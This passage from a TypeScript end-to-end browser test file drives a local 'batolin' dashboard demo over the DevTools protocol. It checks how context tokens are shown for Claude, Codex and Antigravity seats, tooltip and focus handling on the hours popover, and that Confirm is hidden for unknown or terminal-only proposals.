        'document.querySelector("#canvas-meta .pool-collapse-pill") !== null && document.querySelectorAll("#territory-graph .t-pool").length === 0',
      );
      await cdp.clickReal("#canvas-meta .pool-collapse-pill");
      await cdp.waitFor(
        'document.querySelectorAll("#territory-graph .t-pool").length === 2 && document.querySelector("#canvas-meta .pool-collapse-pill") === null',
      );

      assert.deepEqual(cdp.pageErrors, [], `Page errors: ${cdp.pageErrors.join("; ")}`);
      assert.deepEqual(cdp.consoleErrors, [], `Console errors: ${cdp.consoleErrors.join("; ")}`);
    } finally {
      await closePage(cdp, targetId);
    }
  });

  it("displays numerator-only context tokens without a percentage bar alongside full window percentages across Claude, Codex, and Antigravity (#1227)", async () => {
    const { cdp, targetId } = await openPage("about:blank");
    try {
      await cdp.load(`http://127.0.0.1:${demoPort}/`);
      await cdp.send("Emulation.setDeviceMetricsOverride", {
        width: 1440,
        height: 900,
        deviceScaleFactor: 2,
        mobile: false,
      });
      await cdp.waitFor(
        'document.getElementById("status")?.classList.contains("on") && (document.getElementById("line-select")?.options.length ?? 0) > 0',
      );
      await cdp.chooseLine("solo-desk");
      await cdp.waitFor(
        "document.querySelector('#territory-graph [data-seat=\"frontend\"]') !== null && document.querySelector('#territory-graph [data-seat=\"lead\"]') !== null && document.querySelector('#territory-graph [data-seat=\"tests\"]') !== null",
      );
      await cdp.eval(`(() => {
        if (document.querySelector("#triage-dock .triage-stack") !== null) {
          document.querySelector("#triage-dock .triage-pill")?.click();
        }
      })()`);

      const boardAudit = await cdp.eval<{
        feText: string;
        feBars: number;
        feTokenAttr: string | null;
        leadBars: number;
        leadDetail: string | null;
        codexBars: number;
        codexDetail: string | null;
      }>(`(() => {
        const fe = document.querySelector('#territory-graph [data-seat="frontend"]');
        const lead = document.querySelector('#territory-graph [data-seat="lead"]');
        const codex = document.querySelector('#territory-graph [data-seat="tests"]');
        const feTok = fe?.querySelector('.t-node-ctx.is-tokens');
        const leadSub = lead?.querySelector('.t-node-ctx');
        const codexSub = codex?.querySelector('.t-node-ctx');
        return {
          feText: feTok?.textContent ?? "",
          feBars: fe ? fe.querySelectorAll('.t-ctx-fill, .t-ctx-track').length : -1,
          feTokenAttr: feTok?.getAttribute('data-ctx-tokens') ?? null,
          leadBars: lead ? lead.querySelectorAll('.t-ctx-fill').length : -1,
          leadDetail: leadSub?.getAttribute('data-ctx-detail') ?? null,
          codexBars: codex ? codex.querySelectorAll('.t-ctx-fill').length : -1,
          codexDetail: codexSub?.getAttribute('data-ctx-detail') ?? null,
        };
      })()`);
      assert.equal(
        boardAudit.feBars,
        0,
        "Antigravity tokens-only card must not render a percentage bar",
      );
      assert.equal(boardAudit.feTokenAttr, "128400");
      assert.ok(
        boardAudit.feText.includes("128k tok"),
        `expected 128k tok on card, got: ${boardAudit.feText}`,
      );
      assert.equal(boardAudit.leadBars, 1, "Claude window-known card renders its percentage bar");
      assert.equal(boardAudit.leadDetail, "62% (124k / 200k tok)");
      assert.equal(boardAudit.codexBars, 1, "Codex window-known card renders its percentage bar");
      assert.equal(boardAudit.codexDetail, "38% (98k / 258k tok)");

      // Hovering @frontend and @lead visibly surfaces full detailLabel in #canvas-tooltip
      const { text: feTip } = await cdp.hoverForCanvasTooltip(
        '#territory-graph [data-seat="frontend"]',
        { expectedText: "128k tok (window size not reported)" },
      );
      assert.match(feTip, /context: 128k tok \(window size not reported\)/);
      const { text: leadTip } = await cdp.hoverForCanvasTooltip(
        '#territory-graph [data-seat="lead"]',
        { expectedText: "62% (124k / 200k tok)" },
      );
      assert.match(leadTip, /context: 62% \(124k \/ 200k tok\)/);

      await cdp.clickReal('#territory-graph [data-seat="frontend"]');
      await cdp.waitFor(
        '!document.getElementById("seat-drawer").hidden && (document.getElementById("drawer-seat-name")?.textContent ?? "").includes("frontend")',
      );
      const feDrawer = await cdp.eval<{ pillText: string; detailText: string }>(`({
        pillText: document.querySelector('#drawer-health-sec [data-seat-context="tokens_only"]')?.textContent ?? "",
        detailText: document.getElementById('drawer-detail')?.textContent ?? "",
      })`);
      assert.equal(feDrawer.pillText, "Context 128k tok");
      assert.ok(
        feDrawer.detailText.includes("128k tok (window size not reported)"),
        feDrawer.detailText,
      );

      await cdp.click("#drawer-close");
      await cdp.waitFor('document.getElementById("seat-drawer").hidden');
      await cdp.clickReal('#territory-graph [data-seat="lead"]');
      await cdp.waitFor(
        '!document.getElementById("seat-drawer").hidden && (document.getElementById("drawer-seat-name")?.textContent ?? "").includes("lead")',
      );
      const leadDrawer = await cdp.eval<{ pillText: string; detailText: string }>(`({
        pillText: document.querySelector('#drawer-health-sec [data-seat-context="known"]')?.textContent ?? "",
        detailText: document.getElementById('drawer-detail')?.textContent ?? "",
      })`);
      assert.equal(leadDrawer.pillText, "Context 62% (124k / 200k tok) · healthy");
      assert.ok(leadDrawer.detailText.includes("62% (124k / 200k tok)"), leadDrawer.detailText);

      assert.deepEqual(cdp.pageErrors, [], `Page errors: ${cdp.pageErrors.join("; ")}`);
      assert.deepEqual(cdp.consoleErrors, [], `Console errors: ${cdp.consoleErrors.join("; ")}`);
    } finally {
      await closePage(cdp, targetId);
    }
  });

  it("hours without work: suppresses #1094 tooltip over open popover, restores Escape focus, and preserves <input type=time> focus in Ops (#1151)", async () => {
    const { cdp, targetId } = await openPage("about:blank");
    try {
      await cdp.load(`http://127.0.0.1:${demoPort}/`);
      await cdp.send("Emulation.setDeviceMetricsOverride", {
        width: 1440,
        height: 900,
        deviceScaleFactor: 2,
        mobile: false,
      });
      await cdp.waitFor(
        'document.getElementById("status")?.classList.contains("on") && document.getElementById("hours-btn") !== null && !document.getElementById("hours-btn").hidden',
      );

      // 1. Open #hours-popover and hover #hours-btn: #ui-tooltip stays hidden and native title stays removed (#1094)
      await cdp.click("#hours-btn");
      await cdp.waitFor('!document.getElementById("hours-popover").hidden');
      const btnBox = await cdp.eval<{ x: number; y: number }>(`(() => {
        const r = document.getElementById("hours-btn").getBoundingClientRect();
        return { x: Math.round(r.left + r.width / 2), y: Math.round(r.top + r.height / 2) };
      })()`);
      await cdp.send("Input.dispatchMouseEvent", { type: "mouseMoved", ...btnBox });
      await new Promise((r) => setTimeout(r, 80));
      const tipState = await cdp.eval<{
        tipHidden: boolean;
        nativeTitle: string | null;
        ariaExpanded: string | null;
      }>(`(() => {
        const btn = document.getElementById("hours-btn");
        const tip = document.getElementById("ui-tooltip");
        return {
          tipHidden: tip ? tip.hidden : true,
          nativeTitle: btn.getAttribute("title"),
          ariaExpanded: btn.getAttribute("aria-expanded"),
        };
      })()`);
      assert.equal(
        tipState.tipHidden,
        true,
        "#ui-tooltip must stay hidden while #hours-popover is open",
      );
      assert.equal(
        tipState.nativeTitle,
        null,
        "#hours-btn must not keep native title while popover is open",
      );
      assert.equal(tipState.ariaExpanded, "true");

      // 2. Escape closes #hours-popover and returns focus to #hours-btn
      await cdp.send("Input.dispatchKeyEvent", {
        type: "keyDown",
        key: "Escape",
        code: "Escape",
        windowsVirtualKeyCode: 27,
      });
      await cdp.send("Input.dispatchKeyEvent", {
        type: "keyUp",
        key: "Escape",
        code: "Escape",
        windowsVirtualKeyCode: 27,
      });
      await cdp.waitFor('document.getElementById("hours-popover").hidden');
      const afterEsc = await cdp.eval<{
        activeId: string;
        ariaExpanded: string | null;
        ariaLabel: string;
      }>(`(() => {
        const btn = document.getElementById("hours-btn");
        return {
          activeId: document.activeElement?.id ?? "",
          ariaExpanded: btn.getAttribute("aria-expanded"),
          ariaLabel: btn.getAttribute("aria-label") ?? "",
        };
      })()`);
      assert.equal(afterEsc.activeId, "hours-btn", "Escape must return focus to #hours-btn");
      assert.equal(afterEsc.ariaExpanded, "false");
      assert.ok(afterEsc.ariaLabel.length > 0);

      // Moving pointer away restores native title at rest; hovering back shows custom #ui-tooltip without native double-tooltip (#1094)
      await cdp.send("Input.dispatchMouseEvent", { type: "mouseMoved", x: 10, y: 200 });
      await cdp.waitFor(
        'document.getElementById("ui-tooltip").hidden && Boolean(document.getElementById("hours-btn").getAttribute("title"))',
      );
      await cdp.hoverForUiTooltip("#hours-btn", afterEsc.ariaLabel, {
        match: "includes",
        sweepFromEdge: true,
      });
      const hoverAfterClose = await cdp.eval<{ tipHidden: boolean; nativeTitle: string | null }>(
        `(() => {
          const btn = document.getElementById("hours-btn");
          const tip = document.getElementById("ui-tooltip");
          return {
            tipHidden: tip ? tip.hidden : true,
            nativeTitle: btn.getAttribute("title"),
          };
        })()`,
      );
      assert.equal(
        hoverAfterClose.tipHidden,
        false,
        "re-hovering #hours-btn after close must show custom #ui-tooltip",
      );
      assert.equal(
        hoverAfterClose.nativeTitle,
        null,
        "native title must stay stripped while custom #ui-tooltip is visible",
      );

      // 3. Open Ops -> Hours and edit <input type="time">: focus & DOM node identity must survive input events (P0)
      await cdp.click("#hours-btn");
      await cdp.waitFor('!document.getElementById("hours-popover").hidden');
      await cdp.click("#hours-open-ops-btn");
      await cdp.waitFor('!document.getElementById("ops-hours-panel").hidden');
      const hasSpanInputs = await cdp.eval<boolean>(
        'document.querySelectorAll("#hours-spans-list input[type=time]").length >= 2',
      );
      if (!hasSpanInputs) {
        await cdp.click("#hours-add-span-btn");
        await cdp.waitFor(
          'document.querySelectorAll("#hours-spans-list input[type=time]").length >= 2',
        );
      }

      const editRes = await cdp.eval<{
        sameNode: boolean;
        stillFocused: boolean;
        overnightAfterDaytime: boolean;
        overnightAfterNight: boolean;
        saveEnabled: boolean;
      }>(`(() => {
        const inputs = document.querySelectorAll('#hours-spans-list input[type="time"]');
        const fromInp = inputs[0];
        const toInp = inputs[1];
        fromInp.focus();
        fromInp.value = "09:00";
        fromInp.dispatchEvent(new Event("input", { bubbles: true }));
        toInp.value = "17:00";
        toInp.dispatchEvent(new Event("input", { bubbles: true }));
        const overnightAfterDaytime = document.querySelector('#hours-spans-list [data-hours-overnight="true"]') !== null;
        fromInp.focus();
        fromInp.value = "22:30";
        fromInp.dispatchEvent(new Event("input", { bubbles: true }));
        const overnightAfterNight = document.querySelector('#hours-spans-list [data-hours-overnight="true"]') !== null;
        const stillSame = document.querySelectorAll('#hours-spans-list input[type="time"]')[0] === fromInp;
        const saveBtn = document.getElementById("hours-save-spans-btn");
        return {
          sameNode: stillSame,
          stillFocused: document.activeElement === fromInp,
          overnightAfterDaytime,
          overnightAfterNight,
          saveEnabled: saveBtn ? !saveBtn.disabled : false,
        };
      })()`);
      assert.equal(
        editRes.sameNode,
        true,
        "time input must stay the exact same DOM node during edits",
      );
      assert.equal(editRes.stillFocused, true, "time input must keep keyboard focus during edits");
      assert.equal(editRes.overnightAfterDaytime, false);
      assert.equal(editRes.overnightAfterNight, true);
      assert.equal(editRes.saveEnabled, true);

      assert.deepEqual(cdp.pageErrors, [], `Page errors: ${cdp.pageErrors.join("; ")}`);
      assert.deepEqual(cdp.consoleErrors, [], `Console errors: ${cdp.consoleErrors.join("; ")}`);
    } finally {
      await closePage(cdp, targetId);
    }
  });

  it("hides Confirm and confirm passphrase for unknown proposal kinds and user.admit while keeping Reject working (#1304)", async () => {
    const { cdp, targetId } = await openPage("about:blank");
    const PID_UNKNOWN = "propUnknownKind0123456";
    const PID_ADMIT = "propUserAdmit012345678";
    const SHA_UNKNOWN = "U".repeat(43);
    const SHA_ADMIT = "V".repeat(43);
    const nowIso = new Date().toISOString();
    const expSec = Math.floor((Date.now() + 900_000) / 1000);
    try {
      await cdp.send("Page.addScriptToEvaluateOnNewDocument", {
        source: `(() => {
          window.__rpcOps = [];
          const proposals = new Map([
            [${JSON.stringify(PID_UNKNOWN)}, {
              proposal_id: ${JSON.stringify(PID_UNKNOWN)},
              kind: "line.paint",
              may_confirm: true,
              target_here: null,
              rejoin: null,
              expires_at: ${expSec},
              content_sha256: ${JSON.stringify(SHA_UNKNOWN)},
              page: {
                title: "Something this version of batolin does not know (line.paint) — do not confirm; upgrade batolin first",
                widens: [],
                lines: ['  colour: "blue"', "  Id ${PID_UNKNOWN} (line.paint)"],
              },
            }],
            [${JSON.stringify(PID_ADMIT)}, {
              proposal_id: ${JSON.stringify(PID_ADMIT)},
              kind: "user.admit",
              may_confirm: true,
              target_here: null,
              rejoin: null,
              expires_at: ${expSec},
              content_sha256: ${JSON.stringify(SHA_ADMIT)},
              page: {
                title: 'Let "bob" join line "team-line"',
                widens: [],
                lines: ["  check code: 4481-9920"],
              },
            }],
          ]);
          const realFetch = window.fetch.bind(window);
          const RealWS = window.WebSocket;
          window.WebSocket = class extends RealWS {
            addEventListener(type, listener, opts) {
              if (type === "message" && typeof listener === "function") {
                const wrapped = function (ev) {
                  try {
                    const m = JSON.parse(String(ev.data));
                    if (m?.type === "following" && m?.result?.inbox) {
                      m.result.inbox = {
                        rev: 99,
                        joins: [],
                        proposals: [...proposals.values()].map((p) => ({
                          proposal_id: p.proposal_id,
                          kind: p.kind,
                          created: ${JSON.stringify(nowIso)},
                          expires_at: ${expSec} * 1000,
                          may_confirm: true,
                          title: p.page.title,
                        })),
                      };
                      listener.call(this, new MessageEvent("message", { data: JSON.stringify(m) }));
                      return;
                    }
                  } catch {}
                  listener.call(this, ev);
                };
                return super.addEventListener(type, wrapped, opts);
              }
              return super.addEventListener(type, listener, opts);
            }
          };
          window.fetch = async (input, init) => {
            const url = typeof input === "string" ? input : input instanceof Request ? input.url : String(input);
            if ((url === "api" || url.endsWith("/api")) && init?.body) {
              try {
                const body = JSON.parse(String(init.body));
                window.__rpcOps.push({ op: body.op, params: body.params });
                const ok = (result) => new Response(JSON.stringify({ ok: true, result }), {
                  status: 200,
                  headers: { "content-type": "application/json" },
                });
                if (body.op === "joins.list") return ok([]);
                if (body.op === "proposals.list") return ok([...proposals.values()].map((p) => ({
                  proposal_id: p.proposal_id,
                  kind: p.kind,
                  created: ${JSON.stringify(nowIso)},
                  expires_at: ${expSec} * 1000,
                  may_confirm: true,
                  title: p.page.title,
                })));
                if (body.op === "proposal.show") {
                  const p = proposals.get(String(body.params?.proposal_id ?? ""));
                  if (p) return ok(p);
                }
                if (body.op === "proposal.reject") {
                  proposals.delete(String(body.params?.proposal_id ?? ""));
                  return ok({ state: "rejected" });
                }
              } catch {}
            }
            return realFetch(input, init);
          };
        })();`,
      });

      await cdp.load(`http://127.0.0.1:${demoPort}/`);
      await cdp.send("Emulation.setDeviceMetricsOverride", {
        width: 1440,
        height: 900,
        deviceScaleFactor: 2,
        mobile: false,
      });
      await cdp.waitFor(
        'document.getElementById("status")?.classList.contains("on") && (document.getElementById("line-select")?.options.length ?? 0) > 0',
      );
      await cdp.click("#needs-pill");
      await cdp.waitFor(
        `document.querySelector('#triage-dock [data-triage-proposal="${PID_UNKNOWN}"]') !== null && document.querySelector('#triage-dock [data-triage-proposal="${PID_ADMIT}"]') !== null`,
      );

      // 1. Unknown proposal kind: shows details + upgrade notice, no Confirm, no password input on open; Reject works
      await cdp.click(`#triage-dock [data-triage-proposal="${PID_UNKNOWN}"]`);
      await cdp.waitFor(
        '!document.getElementById("proposal-sheet").hidden && document.querySelector(\'#proposal-sheet [data-prop-confirm-guard="unknown_kind"]\') !== null',
      );
      const unknownAudit = await cdp.eval<{
        confirmCount: number;
        passCount: number;
        guardText: string;
        hasDetails: boolean;
        overflowX: number;
      }>(`(() => {
        const sheet = document.getElementById("proposal-sheet");
        return {
          confirmCount: sheet.querySelectorAll('[data-prop-confirm="1"]').length,
          passCount: sheet.querySelectorAll('input[type="password"]').length,
          guardText: sheet.querySelector('[data-prop-confirm-guard="unknown_kind"]')?.textContent ?? "",
          hasDetails: (sheet.textContent ?? "").includes('colour: "blue"'),
          overflowX: sheet.scrollWidth - sheet.clientWidth,
        };
      })()`);
      assert.equal(unknownAudit.confirmCount, 0);
      assert.equal(unknownAudit.passCount, 0);
      assert.match(unknownAudit.guardText, /Upgrade batolin on this computer first/i);
      assert.equal(unknownAudit.hasDetails, true);
      assert.ok(unknownAudit.overflowX <= 1);

      // Click Reject -> passphrase appears -> submit calls proposal.reject (never proposal.confirm)
      await cdp.click("#proposal-sheet .prop-foot button.danger");
      await cdp.waitFor('document.getElementById("prop-passphrase") !== null');
      await cdp.eval(`(() => {
        const p = document.getElementById("prop-passphrase");
        p.value = "reject-unknown-secret";
      })()`);
      await cdp.click("#proposal-sheet .prop-foot button.danger");
      await cdp.waitFor('document.getElementById("proposal-sheet").hidden');
      const rejectedUnknown = await cdp.eval<{ confirmCalls: number; rejectId: string }>(`(() => ({
        confirmCalls: window.__rpcOps.filter((x) => x.op === "proposal.confirm").length,
        rejectId: window.__rpcOps.find((x) => x.op === "proposal.reject")?.params?.proposal_id ?? "",
      }))()`);
      assert.deepEqual(rejectedUnknown, { confirmCalls: 0, rejectId: PID_UNKNOWN });

      // 2. user.admit: shows terminal guidance, no Confirm, no password input on open; Reject works
      await cdp.click(`#triage-dock [data-triage-proposal="${PID_ADMIT}"]`);
      await cdp.waitFor(
        '!document.getElementById("proposal-sheet").hidden && document.querySelector(\'#proposal-sheet [data-prop-confirm-guard="terminal_only"]\') !== null',
      );
      const admitAudit = await cdp.eval<{
        confirmCount: number;
        passCount: number;
        guardText: string;
        overflowX: number;
      }>(`(() => {
        const sheet = document.getElementById("proposal-sheet");
        return {
          confirmCount: sheet.querySelectorAll('[data-prop-confirm="1"]').length,
          passCount: sheet.querySelectorAll('input[type="password"]').length,
          guardText: sheet.querySelector('[data-prop-confirm-guard="terminal_only"]')?.textContent ?? "",
          overflowX: sheet.scrollWidth - sheet.clientWidth,
        };
      })()`);
      assert.equal(admitAudit.confirmCount, 0);
      assert.equal(admitAudit.passCount, 0);
      assert.match(admitAudit.guardText, /batolin invite admit/);
      assert.ok(admitAudit.overflowX <= 1);

      await cdp.click("#proposal-sheet .prop-foot button.danger");
      await cdp.waitFor('document.getElementById("prop-passphrase") !== null');
      await cdp.eval('document.getElementById("prop-passphrase").value = "reject-admit-secret"');
      await cdp.click("#proposal-sheet .prop-foot button.danger");
      await cdp.waitFor('document.getElementById("proposal-sheet").hidden');
      const finalOps = await cdp.eval<{ confirmCalls: number; rejectIds: string[] }>(`(() => ({
        confirmCalls: window.__rpcOps.filter((x) => x.op === "proposal.confirm").length,
        rejectIds: window.__rpcOps.filter((x) => x.op === "proposal.reject").map((x) => x.params?.proposal_id),
      }))()`);
      assert.deepEqual(finalOps, { confirmCalls: 0, rejectIds: [PID_UNKNOWN, PID_ADMIT] });

      assert.deepEqual(cdp.pageErrors, [], `Page errors: ${cdp.pageErrors.join("; ")}`);
      assert.deepEqual(cdp.consoleErrors, [], `Console errors: ${cdp.consoleErrors.join("; ")}`);
    } finally {
      await closePage(cdp, targetId);
    }
  });
});
